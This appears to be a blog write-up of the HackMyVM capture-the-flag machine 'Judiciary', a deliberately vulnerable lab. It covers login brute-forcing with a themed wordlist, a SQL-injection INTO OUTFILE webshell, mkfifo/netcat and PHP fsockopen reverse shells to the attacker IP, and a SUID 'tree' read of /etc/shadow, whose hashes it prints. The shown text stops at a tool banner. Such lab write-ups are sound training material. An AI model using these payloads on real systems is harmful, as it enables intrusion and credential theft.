---
title: Write-up Judiciary on HackMyVM
author: eMVee
date: 2026-11-26 00:00:00 +0800
categories: [CTF, HackMyVM]
tags: [HackMyVM, Linux, OSCP, brute force, custom wordlist, SQLi, SQLmap, SUID, tree]
render_with_liquid: false
---

![Image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261011132542.png){: .right width="300"}
Judiciary is a challenging machine that mirrors a compromised judicial records management infrastructure under threat by the 'NullSec Collective'. Breach mechanics require weaponizing standard logic gate parameters across web, database, and system binary boundaries to climb up to `root` privileges.

- **Machine:** [Judiciary](https://downloads.hackmyvm.eu/judiciar.zip)
- **Difficulty:** Medium  
- **Keywords:** HTTP Brute Forcing, SQLi, SUID `tree`, arbitrary file leak, Linux Privilege Escalation.

Get ready to rumble!

## Getting started
Every successful breach simulation begins with active network reconnaissance to isolate the target asset within our virtual subnet environment.

We run an initial ARP sweep across the local network interface to detect active virtual NIC profiles.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ sudo arp-scan --localnet
Interface: eth0, type: EN10MB, MAC: 08:00:27:24:46:73, IPv4: 10.0.2.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.0.2.1        52:54:00:12:35:00       QEMU
10.0.2.2        08:00:27:95:96:37       PCS Systemtechnik GmbH
10.0.2.29       08:00:27:0a:7c:ae       PCS Systemtechnik GmbH

3 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.995 seconds (128.32 hosts/sec). 3 responded

┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ ip=10.0.2.29
```
The target machine is identified on IP node **`10.0.2.29`**. We store this into a terminal environment variable for streamlined deployment execution.

## Enumeration
Next, we conduct a comprehensive, ports scanning cycle combined with standard script logic (`-sC`) and engine version detection (`-sV`) to expose the network footprint.
```bash                                                                
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ sudo nmap -sC -sV -T4 -p- $ip 
[sudo] password for emvee: 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-10-05 20:24 +0200
Nmap scan report for 10.0.2.29
Host is up (0.00069s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.6 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.66 ((Ubuntu))
|_http-server-header: Apache/2.4.66 (Ubuntu)
|_http-title: Home - The Judiciary Portal
MAC Address: 08:00:27:0A:7C:AE (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.83 seconds


```

The reconnaissance scan delivers crucial insights into the target operating surface:
- **Port 22 (SSH):** Running OpenSSH 10.2p1 on a modern Ubuntu base. Useful for stable terminal hijacking once system user hashes are cracked.
- **Port 80 (HTTP):** Running an Apache 2.4.66 server displaying the web application container title: _Home - The Judiciary Portal_. This indicates that our initial exploitation chain must target web layers.

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223600.png){: width="700" height="400" }

At the top of the page, a crisp navigation menu offers standard public links: **Home**, **Court Schedules**, **Jurisprudence**, and **About us**. Tucked neatly beneath the layout sits the entry point we are ultimately looking for: the **Legal Professionals Portal**, marked by a prominent button prompting users to **"Log in with eID / Bar Card."**

But rushing to the login screen would be a rookie mistake. A good hacker always reads the room first.

Right in the center of the page, a breaking press release catches our eye: _High-Tech Crime – October 10, 2026_. The state has officially launched a criminal trial against the notorious hacktivist collective known as **NullSec**. The charge? A massive, high-stakes server intrusion and data theft compromising state infrastructure. The sidebar confirms the case is currently active under docket number **ZA-2026-4401: State vs. NullSec Collective**.

This public announcement is pure gold. It tells us that the judiciary network is currently fighting off an active breach, and somewhere in those system logs lies our way in. However, to build a complete profile of our target and crack the credential format, we cannot rely on the homepage alone. We need to gather more intelligence.

Let's begin our reconnaissance by inspecting the other available pages, **Court Schedules**, **Jurisprudence**, and **About us**, one by one, to see what else the administrators left exposed in the public directory.

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223628.png){: width="700" height="400" }

Our first stop is the **Court Schedules** page. The registry provides a clean table of upcoming public and restricted hearings. We scan the entries one by one, looking for a crack in the armor.

On October 16, there is a public tax fraud case (`CR-2026-8819`), followed by corporate disputes and environmental reviews later in the month. Finally, we spot our target docket: on November 15, 2026, **ZA-2026-4401: State vs. NullSec Collective** is scheduled for 02:00 PM in _High-Security Vault 4_, marked as strictly **Restricted**. While this confirms the high-security nature of the case, the page itself doesn't offer any immediate technical leverage or credential leaks. It is a dead end for initial access.

Disappointed but not discouraged, we move along the menu bar to inspect the next public page: **Jurisprudence**.


![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223706.png){: width="700" height="400" }

We land on the **Jurisprudence Bank** page, hoping to find an unredacted PDF or a careless comment left behind by a clerk. Instead, we find a repository of published rulings and historical verdicts.

Right at the top sits an _Interlocutory Ruling_ for our target case: **State of the Netherlands v. NullSec Hacktivist Collective (Case 4401)**. The summary describes a fierce legal battle regarding whether compromised digital server access logs can even be admitted as primary evidence. The defense counsel, representing NullSec, argued that the network logs were obtained illegally. The court, however, ruled the evidence admissible under strict, in-camera parameters. There is a link to _View official ruling archive →_, but clicking it leads to a heavily sanitized public text.

Below that, we see final judgments for phishing operations (`CR-2026-1092`) and corporate liability evaluation (`CR-2026-8819`), along with registry filters that are locked tight.

At the bottom of the page, a subtle warning box catches our attention: **Restricted Access**. It states that _unredacted full-text verdicts are exclusively accessible to registered attorneys and court clerks_, followed by another link to the **Professional Login**.

Once again, no juice attack vector is available yet. Publicly available judicial archives are clean. No credentials, no low-hanging fruit, and no software version leaks. Our choices are narrowing. With only one public page left unvisited in the main menu, we click on the final tab **About us**. It’s time to find out who runs this infrastructure.
![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223740.png){: width="700" height="400" }

Our last hope for open source intelligence lies within the **About the District Court** page. We comb through the text, but it reads like a standard corporate brochure.

The site lists their mission statement regarding independent and effective justice, along with their core values: _Independence_, _Impartiality_, and _Transparency_. However, scrolling down brings us to a more serious section: a **Digital Infiltration Response Notice**. Here, the court acknowledges the recent malicious infrastructure incidents targeting vital government services and states that the _Digital Integrity Division_ has heavily scaled up verification protocols to protect active trial database records.

Further down, we find statistics showing over 120 active magistrates and 45,000 resolved cases annually, alongside their physical contact address at _Lady Justice Square 1337, Amsterdam_. At the very bottom, a final prompt reads: _Are you a defense counsel or clerk looking for digital archives? Go to Portal Login._

Once again, no names, no exposed configuration configurations, and no leaked IDs. The public-facing side of the website is entirely airtight.

Realizing there is nothing left to exploit from a passive browsing perspective, we make a strategic decision to navigate back to the **Home** page. We have confirmed two undeniable facts during our tour: the network is actively being audited due to the NullSec breach, and the only way to pivot deeper into the system is to face the **Portal Login** head-on. It’s time to stop looking at public announcements and start breaking our way through the credential gate.


![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261004205638.png){: width="700" height="400" }

Back on the homepage, we follow the main lead and click on **"Read full case details →"** for the NullSec Collective trial. This action opens a public release dossier titled **Case Dossier: State vs. NullSec Collective (ZA-2026-4401)**, and it immediately delivers the payload of intelligence we desperately needed.

As we read through the litigation metadata, the actors of this digital battlefield are finally revealed:
- **Presiding Justice:** Judge Mental
- **Lead Prosecutor:** Victor Verdict
- **The Defendant:** Robin Banks (the alleged mastermind behind the NullSec compromises)
- **Defense Counsel:** Attorney **Ali Bee**

Next to Ali Bee's name sits the golden ticket: her verified professional badge number: **`BAR-1337-NL`**.

The dossier goes on to explain that due to the severity of the cyber intrusion, the court registry has locked down the network. Crucially, the text notes that _Attorney Bee's specialized registry profile remains the sole gateway authorized to interact with the high-tech defense briefs for this cluster._ If we want to see the evidence files and exploit the backend, we _must_ impersonate Ali Bee.

At the bottom of the page, a **Registry Notice for Legal Clerks** solidifies our tactical plan. It notes that standard index searches using plain names are suspended, and clerks must enter the attorney's verified professional badge identification sequence following the strict format: **`BAR-XXXX-NL`**.

We now have everything we need to mount an attack:
1. We know our target user is **Ali Bee**.
2. We have her exact username: **`BAR-1337-NL`**.
3. We have deduced the exact structural format of the court's authentication strings (`BAR-XXXX-NL`), which confirms the dummy accounts in the registry likely span from `BAR-1000-NL` to `BAR-2000-NL`.

With this intelligence in hand, we leave the public portal behind and navigate straight to the **Professional Login** page. It’s time to spin up **Crunch** and **Hydra** to force our way through the gates.

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223803.png){: width="700" height="400" }

We navigate to the secure login screen (`login.php`) to test our collected intelligence. The interface is remarkably stark and locked down. Unlike public portals, there are no helpful HTML placeholders like `e.g., BAR-1000-NL` inside the inputs, and no explicit formatting hints are displayed on the card.

The screen simply demands two parameters: a **Professional Identity Number (BAR-ID)** and a **Password**, alongside a notice stating: _"Secure access for verified legal professionals or use registry credentials."_

This minimalist design means a blind brute-force attack would get lost in the noise. However, because we thoroughly audited the public **Case Dossier (ZA-2026-4401)** beforehand, we already hold the keys to this structural puzzle:
1. We know from the dossier's registry notice that the target format is strictly **`BAR-XXXX-NL`** (where `XXXX` represents a 4-digit sequence spanning from 0000 to 9999).
2. We know our specific target is the defense counsel, **Ali Bee**, whose exact identity code was leaked as **`BAR-1337-NL`**.

The login form uses secure prepared statements, meaning standard SQL injection authentication bypasses will fail. We have the exact user identity, but we lack the passcode. Spraying the entire `rockyou.txt` wordlist against the form would be loud, inefficient, and likely trigger monitoring systems.

Instead, we opt for an intelligent, context driven approach. By analyzing the linguistic theme of our target application (the judiciary infrastructure), we can isolate highly specific legal, judicial, and case-related keywords. We extract a custom wordlist directly from `rockyou.txt` using a refined regular expression.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ grep -i -E "judiciary|court|lawyer|attorney|judge|legal|law|justice|gavel|verdict|defense|prosecutor|counsel|supreme|alibi|clerk|docket|evidence|brief|motion" /usr/share/wordlists/rockyou.txt > passwords.txt 

┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ wc passwords.txt                  
 13411  13541 145161 passwords.txt

```
This operations drops our keyspace down from millions of chaotic strings to a highly potent stash of **13,411 context specific passwords**.

Since we have a confirmed, static username identity for the active defense counsel, we do not need to cycle through user accounts. We feed our unique identifier and the freshly generated dictionary file into our multi threaded custom authentication brute forcer, [**brutus.py**](https://github.com/eMVee-NL/BRUTUS).

```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ python3 brutus.py -u http://10.0.2.29/login.php -l BAR-1337-NL -P passwords.txt -t 40 -m R -c ""

    ▄▄▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄▄▄   ▄▄▄▄   ▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄ ▄▄▄▄   ▄▄▄▄   ▄▄▄▄▄▄▄▄▄▄ 
    ███▓┌─ ███▓┐ ███▓┌─ ███▓┐ ███▓│  ███▓│    ███▓┌── ███▓│  ███▓│ ▄██▓┌─ ███▓│
    ████▄▄▄██▀┌┘ ████▄▄▄██▀┌┘ ███▓│  ████│ ░░ ███▓│░░ ███▓│  ████│ ▀███▄▄▄▄▄ ─┘
    ███▓┌─ ███▄┐ ███▓┌─ ███▄┐ ███▓│  ███▓│ ▒▒ ███▓│▒▒ ███▓│  ███▓│ ▄▄▄▄┌─ ███▓│
    ▓███▄▄▄█▓┌─┘ ▓███│  ███▓│ └▓██▄▄▄█▓┌─┘ ▀▀ ███▓│▀▀ └▓██▄▄▄█▓┌─┘ ▓███▄▄▄██▓┌┘
     ────────┘    ───┘   ───┘   ───────┘       ───┘     ───────┘    ─────────┘ 
    
[*] Target Endpoint: http://10.0.2.29/login.php
[*] Evaluation Mode: R | Criteria: ''
[*] Total Keyspace  : 13411 pairs
[*] Deployment Pools: 40 active connections
[*] Configured Agent: brutus
[*] Route Proxy Base: None
[*] Execution Started: 2026-10-04 19:01:59

[+] INFILTRATION CREDENTIALS DISCOVERED!                                                                      
[+] Username: BAR-1337-NL
[+] Password: thebestlawyer
[*] Execution Ended  : 2026-10-04 19:02:06
[*] Total Duration   : 7.20 seconds

```
The multi threaded engine sweeps through the custom keyspace in just **7.20 seconds**. The lack of endpoint throttling on the registry gateway allows us to instantly verify the correct matching profile block.

We have successfully cracked the gateway:
- **Username:** `BAR-1337-NL`
- **Password:** `thebestlawyer`

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261004205935.png){: width="700" height="400" }

We drop the credentials directly into the login form and watch the gate open. We are inside the authenticated perimeter.

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261004205959.png){: width="700" height="400" }

Upon successful authentication, the server sets our session token and redirects us to `dashboard.php`. We are officially inside the **Attorney Central Desk** profile of Ali Bee (`BAR-1337-NL`).

The page instantly reflects the high-stakes environment under the hood. A large, crimson advisory banner warns users: **"CRITICAL IT ADVISORY: SECURITY INCIDENT MITIGATION IN PROGRESS"**. The text notes that the _Judicial Systems Command_ is actively working to isolate an ongoing infrastructure intrusion triggered by the very group we read about on the homepage: the **NullSec Collective**.

The dashboard maps out all active high-tech defense mandates legally assigned to Ali Bee's profile. Clicking any of these references takes us deeper into the case:
1. **ZA-2026-4401**: _State vs. NullSec Collective_ (Defendant: Robin Banks) - `On Trial`
2. **ZA-2026-1092**: _Port Authority vs. BytePirates Group_ (Defendant: Jan de Hacker) - `Scheduled`
3. **ZA-2026-3112**: _Central Bank vs. CEO Fraud Syndicate_ (Defendant: Phish Hamilton) - `Review`
4. **ZA-2026-5055**: _Ministry of Defense vs. BotNet Controller_ (Defendant: Sam Snerk) - `Active`
5. **ZA-2026-7781**: _Aerospace Labs vs. APT-42 Shadow Group_ (Defendant: Elena Rostova) - `Awaiting`

By opening the file for case **ZA-2026-4401**, we uncover an archived chat log containing a cryptic riddle left behind by the intruders. A closer analysis of the conversation reveals subtle indicators pointing toward a local privilege escalation vector they have deliberately engineered for future infrastructure deployment.

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261003194310.png){: width="700" height="400" }

While digging through the isolated case directories of case **ZA-2026-4401**, we stumble upon a highly valuable asset left behind in the filesystem: a backup file of an offensive tool titled `nullsec_exploit.py.bak`. We use `curl` to review the file contents directly from the web root.

```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ curl http://10.0.2.29/uploads/ZA-2026-4401/BAR-1337-NL/nullsec_exploit.py.bak
import sys
import requests

if len(sys.argv) < 5:
    print("Usage: python3 nullsec_exploit.py <XXXX> <PHPSESSID> <LHOST> <LPORT>")
    print("Example: python3 nullsec_exploit.py 1234 abcde12345... 10.0.2.15 4444")
    sys.exit(1)

bar_suffix = sys.argv[1]
session_id = sys.argv[2]
lhost = sys.argv[3]
lport = sys.argv[4]

full_bar_number = f"BAR-{bar_suffix}-NL"
target_url = "http://judiciary.hmv"
session_cookie = {"PHPSESSID": session_id}

shell_payload = f'<?php $sock=fsockopen("{lhost}",{lport});exec("/bin/sh -i <&3 >&3 2>&3");?>'

payload_data = {
    'bar_number_auth': full_bar_number,
    'document_type': 'Evidentiary_Brief',
    'destination_vault': 'judiciary'
}

files = {
    'attached_package': ('malicious_motion.phtml', shell_payload.encode(), 'application/x-httpd-php')
}

print(f"[*] Simulating high-privileged e-filing transmission for account: {full_bar_number}")
print(f"[*] Deploying reverse shell payload targeting execution callback to {lhost}:{lport}")
print(f"[*] Target gateway: {target_url}")

try:
    response = requests.post(target_url, data=payload_data, files=files, cookies=session_cookie, timeout=10)
    
    if response.status_code == 200:
        print("[+] Transmission sequence finished.")
        print("[+] Reverse shell payload successfully ingested.")
    else:
        print(f"[-] Gateway returned unexpected status: {response.status_code}")
except Exception as e:
    print(f"[-] Interception sequence failed: {e}")

```
This Python script is an automated exploit designed to interact with a high-privileged backend handler at `http://judiciary.hmv`. By reading through its logic, we can glean critical insights into the internal upload rules:
1. **Dynamic Parameterization:** The script requires four command-line arguments: a 4-digit BAR suffix (`XXXX`), our current authenticated `PHPSESSID` cookie, and a local listening host (`LHOST`) and port (`LPORT`) for receiving the reverse callback.
2. **The Extension Bypass Rule:** The code explicitly names the payload file `malicious_motion.phtml` and content-types it as `application/x-httpd-php`. This reveals that the webserver's execution parser evaluates **`.phtml`** extensions as native PHP, bypassing rigid `.php` filtering policies while maintaining execution logic.
3. **The Embedded Reverse Shell:** It compiles a compact, native PHP reverse shell payload designed to establish a duplex network stream directly into a listening agent.
    ```php
    <?php $sock=fsockopen("{lhost}",{lport});exec("/bin/sh -i <&3 >&3 2>&3");?>
    ```
    

This code acts as a cheat sheet for our target infrastructure. However, because the frontpage upload portals are currently disabled we cannot use this scenario.

Instead of this scenario we have to go back to the dashboard of the lawyer.

## Initial access
On the dashboard, we notice a module labeled **`System Ingestion Log Query`** featuring an input field designed to search through archive profiles. This configuration immediately signals a potential SQL Injection (SQLi) vector. To test this entry point and verify if we can force the backend to render the entire database index on the website, we submit a classic SQLi payload.
```SQL
'or 1 = 1 ; -- -
```
![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261004210522.png){: width="700" height="400" }

If there is a miconfiguration we are able to create a new file on the server. In this case we create a new PHP webshell on the victim.
```SQL
' UNION SELECT '<?php system($_GET["cmd"]); ?>', '2' INTO OUTFILE '/var/www/html/uploads/shell.php'-- -
```

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002223400.png){: width="700" height="400" }

Next, we navigate to the following URL to interact with our newly deployed web shell and execute the `id` command to verify our execution privileges.
```
http://10.0.2.29/uploads/shell.php?cmd=id
```

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002222929.png){: width="700" height="400" }

The output confirms that the command executes successfully under the context of the **`www-data`** system account. This is an excellent indicator, as it verifies that the application layer is processing our system directives flawlessly and that we hold the necessary environment privileges to initialize a stable reverse shell back to our attacker machine.

Before passing this configuration to the exploit string, we prepare a local terminal interface network listener using Netcat (`nc`).
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ nc -lvp 8888 
listening on [any] 8888 ...
```

Since the `shell.php` backdoor successfully parses system strings, we look to establish an interactive socket bridge back to our security testing terminal. Standard basic callbacks can fail on rigid modern systems, so we deploy a robust, named pipe (`mkfifo`) payload execution vector.
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.0.2.3 8888 >/tmp/f
```
To ensure the web gateway parses the control parameters perfectly without splitting the execution query, we convert the malicious string into its URL-encoded format.
```
rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7Csh%20-i%202%3E%261%7Cnc%2010.0.2.3%208888%20%3E%2Ftmp%2Ff
```

![image](/assets/img/WriteUp/HackMyVM/Judiciary/Pasted-image-20261002224703.png){: width="700" height="400" }

The moment the web server processes our input, the named pipe triggers an internal connection callback. Our local listener instantly catches the transmission, landing us straight inside the operating layer of the machine.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ nc -lvp 8888
listening on [any] 8888 ...
10.0.2.29: inverse host lookup failed: Unknown host
connect to [10.0.2.3] from (UNKNOWN) [10.0.2.29] 41596
sh: 0: can't access tty; job control turned off
$ whoami;id;hostname
www-data
uid=33(www-data) gid=33(www-data) groups=33(www-data)
judiciary
$ 


```
We are officially inside the target network structure! Our access is currently running restricted underneath the default web server identity footprint: **`www-data`** (UID 33). Job control is disabled, but we have a stable foothold on host **`judiciary`** to begin local enumeration for privilege escalation pathways.

Now that we possess an interactive low privileged foothold as `www-data`, our objective shifts to mapping the local kernel and binary landscape for security misconfigurations

## Privilege escalation
We start our local enumeration cycle by searching for executable binaries that have the **SUID (Set Owner User ID)** bit enabled. These files always run with the privileges of the file owner (which is often `root`), making them a prime target for privilege escalation if misconfigured.
```bash
$ find / -perm -u=s -type f 2>/dev/null
/usr/lib/openssh/ssh-keysign
/usr/lib/cargo/bin/sudo
/usr/lib/cargo/bin/su
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/tree
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/passwd
/usr/bin/su
/usr/bin/ntfs-3g
/usr/bin/umount
/usr/bin/chfn
/usr/bin/sudo.ws
/usr/bin/chsh
/usr/bin/fusermount3
/usr/bin/gpasswd
/snap/core24/2124/usr/bin/chfn
/snap/core24/2124/usr/bin/chsh
/snap/core24/2124/usr/bin/gpasswd
/snap/core24/2124/usr/bin/mount
/snap/core24/2124/usr/bin/newgrp
/snap/core24/2124/usr/bin/passwd
/snap/core24/2124/usr/bin/su
/snap/core24/2124/usr/bin/sudo
/snap/core24/2124/usr/bin/umount
/snap/core24/2124/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core24/2124/usr/lib/openssh/ssh-keysign
/snap/core24/2124/usr/lib/polkit-1/polkit-agent-helper-1
/snap/core24/1643/usr/bin/chfn
/snap/core24/1643/usr/bin/chsh
/snap/core24/1643/usr/bin/gpasswd
/snap/core24/1643/usr/bin/mount
/snap/core24/1643/usr/bin/newgrp
/snap/core24/1643/usr/bin/passwd
/snap/core24/1643/usr/bin/su
/snap/core24/1643/usr/bin/sudo
/snap/core24/1643/usr/bin/umount
/snap/core24/1643/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core24/1643/usr/lib/openssh/ssh-keysign
/snap/core24/1643/usr/lib/polkit-1/polkit-agent-helper-1
$ 
```
While standard administrative commands like `passwd`, `sudo`, and `su` populate the default listings, a massive anomaly stands out immediately:
- `/usr/bin/tree`
The standard **`tree`** binary is running with active SUID root permissions! Because this is a utility meant for directory mapping, giving it SUID root allows us to leverage its native arguments to break straight out of our unprivileged container sandbox.

Armed with the knowledge that `/usr/bin/tree` carries an active SUID root configuration, we execute our specialized content disclosure bypass. By leveraging the `--fromfile` argument, we force the privileged process to treat the protected system shadow database as an input path file
```bash
$ tree --fromfile /etc/shadow
/etc/shadow
├── _apt:*:20691:0:99999:7:::
├── _chrony:!*:20691::::::
├── backup:*:20691:0:99999:7:::
├── bin:*:20691:0:99999:7:::
├── daemon:*:20691:0:99999:7:::
├── dhcpcd:!*:20691:::::1:
├── fwupd-refresh:!*:20691::::::
├── games:*:20691:0:99999:7:::
├── irc:*:20691:0:99999:7:::
├── jcase:$y$j9T$w9dh6tKMIFeWrMzukZjOa
│   └── $mWO
│       └── fQGCxTkqCJfOCIuenTeV3WZncHLmFutOrr2wrR5:20730:0:99999:7:::
├── jmental:$y$j9T$29SCT5tatLzvIiqsZxCKx.$UBfg
│   └── IICOqW6M0ZKf
│       └── mlGHUZaXrlUWkknNdRlgojkn
│           └── :20730:0:99999:7:::
├── landscape:!:20691::::::
├── list:*:20691:0:99999:7:::
├── lp:*:20691:0:99999:7:::
├── mail:*:20691:0:99999:7:::
├── man:*:20691:0:99999:7:::
├── messagebus:!*:20691::::::
├── mlaw:$y$j9T$df1bLGJlkkg.2AixeAUzJ1$G0c.vQ2lNnb
│   └── VCm2eUTBZPIRK
│       └── u8a9sts7KUfEe7CnB:20730:0:99999:7:::
├── mysql:!*:20723:::::1:
├── news:*:20691:0:99999:7:::
├── nobody:*:20691:0:99999:7:::
├── polkitd:!*:20691::::::
├── proxy:*:20691:0:99999:7:::
├── root:*:20691:0:99999:7:::
├── sshd:!*:20723::::::
├── suedoe:$y$j9T$MLNg6eSO6L91QBZgRx09i
│   └── $qEzd6cUNruHeWP8TwFqZkVH46ILfGrLbuYJm7JZH7J2:20730:0:99999:7:::
├── sync:*:20691:0:99999:7:::
├── sys:*:20691:0:99999:7:::
├── syslog:!:20691::::::
├── systemd-network:!*:20691:::::1:
├── systemd-resolve:!*:20691:::::1:
├── tcpdump:!*:20691:::::1:
├── tss:!*:20691::::::
├── usbmux:!:20691::::::
├── uucp:*:20691:0:99999:7:::
├── uuidd:!:20691::::::
└── www-data:*:20691:0:99999:7:::

```
As shown above, `tree` has successfully leaked the contents of `/etc/shadow`! 
However, we hit a unique obstacle: modern Linux distributions hash credentials using **yescrypt** string formats. We paste the information in a local file on our Kali Linux machine.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ nano tree_shadow 

┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ cat tree_shadow 
/etc/shadow
├── _apt:*:20691:0:99999:7:::
├── _chrony:!*:20691::::::
├── backup:*:20691:0:99999:7:::
├── bin:*:20691:0:99999:7:::
├── daemon:*:20691:0:99999:7:::
├── dhcpcd:!*:20691:::::1:
├── fwupd-refresh:!*:20691::::::
├── games:*:20691:0:99999:7:::
├── irc:*:20691:0:99999:7:::
├── jcase:$y$j9T$w9dh6tKMIFeWrMzukZjOa
│   └── $mWO
│       └── fQGCxTkqCJfOCIuenTeV3WZncHLmFutOrr2wrR5:20730:0:99999:7:::
├── jmental:$y$j9T$29SCT5tatLzvIiqsZxCKx.$UBfg
│   └── IICOqW6M0ZKf
│       └── mlGHUZaXrlUWkknNdRlgojkn
│           └── :20730:0:99999:7:::
├── landscape:!:20691::::::
├── list:*:20691:0:99999:7:::
├── lp:*:20691:0:99999:7:::
├── mail:*:20691:0:99999:7:::
├── man:*:20691:0:99999:7:::
├── messagebus:!*:20691::::::
├── mlaw:$y$j9T$df1bLGJlkkg.2AixeAUzJ1$G0c.vQ2lNnb
│   └── VCm2eUTBZPIRK
│       └── u8a9sts7KUfEe7CnB:20730:0:99999:7:::
├── mysql:!*:20723:::::1:
├── news:*:20691:0:99999:7:::
├── nobody:*:20691:0:99999:7:::
├── polkitd:!*:20691::::::
├── proxy:*:20691:0:99999:7:::
├── root:*:20691:0:99999:7:::
├── sshd:!*:20723::::::
├── suedoe:$y$j9T$MLNg6eSO6L91QBZgRx09i
│   └── $qEzd6cUNruHeWP8TwFqZkVH46ILfGrLbuYJm7JZH7J2:20730:0:99999:7:::
├── sync:*:20691:0:99999:7:::
├── sys:*:20691:0:99999:7:::
├── syslog:!:20691::::::
├── systemd-network:!*:20691:::::1:
├── systemd-resolve:!*:20691:::::1:
├── tcpdump:!*:20691:::::1:
├── tss:!*:20691::::::
├── usbmux:!:20691::::::
├── uucp:*:20691:0:99999:7:::
├── uuidd:!:20691::::::
└── www-data:*:20691:0:99999:7:::

```
Because these hashes natively contain forward slashes (`/`), `tree` interprets those characters as directory separators, breaking high entropy hashes (such as `jmental`, `jcase`, and `mlaw`) into multiline branching sub nodes (`├──` and `└──`).

John the Ripper cannot understand fragmented directory trees. To turn these broken lines back into valid cryptographic strings, we save the raw terminal output into a local file named `tree_shadow` and pass it into our purpose-built reconstruction utility: [**Tree-into-Shadow.py**](https://github.com/eMVee-NL/Tree-into-Shadow).


```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ python3 Tree-into-Shadow.py -i tree_shadow -o shadow.txt

⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⠖⠒⠢⣄⣀⡀⣀⣀⠀⡠⠔⠒⠒⢤⡀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡴⡇⠀⠀⠀⠁⠠⡋⠀⠀⠙⠦⠀⠀⠀⠀⣧⠤⣀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⡠⠖⠊⠑⠲⣄⣀⣠⠖⠘⠛⠀⠀⠀⠀⠀⠀⠀⠀⠁⠀⢸⠇⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣸⣇⡀⠀⠀⠈⠁⠀⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠋⠲⣄⠀⠀
⠀⠀⠀⠀⣠⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡼⠂⠀
⠀⠀⠀⢀⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⠀⢱⠀⠀⠀⠀⠀⠀⠀⠐⠺⡄⠀⠀
⠀⡠⠊⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⡀⠀⢀⡼⠀⠀⠀⠀⠀⠀⠀⠀⢀⡇⠀⠀
⢰⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠈⠉⠁⡹⠀⠀⠀⣄⣀⡠⠟⢘⣯⣀⠀⠀
⠸⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡷⠺⡍⠒⣿⣀⣠⡀⠀⠀⠀⠀⠀⠈⠀⠈⡷⠀
⠀⢸⠚⠉⠀⠀⠀⠀⠀⠀⠀⠀⢀⣶⠺⡁⠀⠙⠚⠀⠁⡏⢧⣀⡄⠀⠀⠀⠀⠐⠒⣇⠀
⠀⠸⣄⣀⣰⠀⠀⠀⠀⠀⠀⠲⣟⣿⡦⣷⠀⠀⠀⠀⢠⠁⣸⣿⣷⢶⡆⢀⣤⡀⣠⡾⠁
⠀⠀⠀⠀⠱⣀⠀⢀⡱⠄⠤⠜⠋⠻⡄⠀⠀⠀⠀⠀⣸⣴⡿⣏⠀⢀⣭⣁⣀⡽⠁⠀⠀
⠀⠀⠀⠀⠀⠀⠈⠀⠀⠀⠀⠀⠀⠀⠸⠀⠀⠀⠀⠀⣿⡼⠁⠀⠉⠉⠀⠀⠀⠀⠀⠀⠀
